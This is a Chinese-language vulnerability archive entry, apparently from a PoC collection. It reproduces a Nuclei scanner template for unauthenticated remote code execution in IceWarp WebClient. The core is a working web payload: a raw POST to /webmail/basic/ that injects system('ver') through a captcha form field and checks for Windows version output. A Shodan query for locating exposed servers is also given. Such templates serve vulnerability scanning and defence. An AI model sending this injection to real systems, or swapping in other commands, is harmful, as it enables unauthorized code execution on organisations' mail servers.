---
title: 'icewarp-webclient-rce: IceWarp WebClient - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: icewarp
product: IceWarp WebClient
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-webclient-rce.yaml
biupoc_url: https://poc.biu.life/ti/FLJcz99IFF4aJHFStsJOpTbUYnqCH_nxUHL1obLFI3V4JhvUt9xguxOAhy4m1kfkpcVsRhdauYFD6uZN9Hyvty9qkLpKNgd2WcBWnYoWLvgNM0c
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-webclient-rce.yaml
- https://s4e.io/tools/icewarp-webclient-remote-code-execution
- https://nvd.nist.gov/vuln/detail/CVE-2023-40779
- https://www.helpnetsecurity.com/2026/03/04/icewarp-rce-cve-2025-14500/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-webclient-rce.yaml
- https://www.cvedetails.com/cve/CVE-2023-40779/
- https://www.thehackerwire.com/critical-icewarp-rce-unauthenticated-command-injection-exploits-x-file-operation-header-cve-2025-14500/
- https://github.com/H4K6/Goby-POC/blob/main/IceWarp_WebClient_basic_RCE.json
---

# icewarp-webclient-rce: IceWarp WebClient - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FLJcz99IFF4aJHFStsJOpTbUYnqCH_nxUHL1obLFI3V4JhvUt9xguxOAhy4m1kfkpcVsRhdauYFD6uZN9Hyvty9qkLpKNgd2WcBWnYoWLvgNM0c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IceWarp WebClient
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IceWarp WebClient is susceptible to remote code execution.

## PoC

```yaml
id: icewarp-webclient-rce

info:
  name: IceWarp WebClient - Remote Code Execution
  author: gy741
  severity: critical
  description: |
    IceWarp WebClient is susceptible to remote code execution.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
    cpe: cpe:2.3:a:icewarp:icewarp:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"icewarp"
    product: icewarp
    vendor: icewarp
  tags: icewarp,rce,vuln

http:
  - raw:
      - |
        POST /webmail/basic/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        _dlg[captcha][target]=system(\'ver\')\

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Microsoft Windows [Version"

      - type: status
        status:
          - 302
# digest: 490a0046304402204389603e3c152b577f8ad301f42c0d9dbb4d9ee972ba27647a5e79f52c1f5a3c02205bbccf5e82f1fa2bcff094fc78bcd39b8d222dee148b2436a160505683706318:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_icewarp-webclient-rce-icewarp-webclient-remote-code-execution.yaml`](../../pocs/2025/2025_icewarp-webclient-rce-icewarp-webclient-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-webclient-rce.yaml
- https://s4e.io/tools/icewarp-webclient-remote-code-execution
- https://nvd.nist.gov/vuln/detail/CVE-2023-40779
- https://www.helpnetsecurity.com/2026/03/04/icewarp-rce-cve-2025-14500/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-webclient-rce.yaml
- https://www.cvedetails.com/cve/CVE-2023-40779/
- https://www.thehackerwire.com/critical-icewarp-rce-unauthenticated-command-injection-exploits-x-file-operation-header-cve-2025-14500/
- https://github.com/H4K6/Goby-POC/blob/main/IceWarp_WebClient_basic_RCE.json
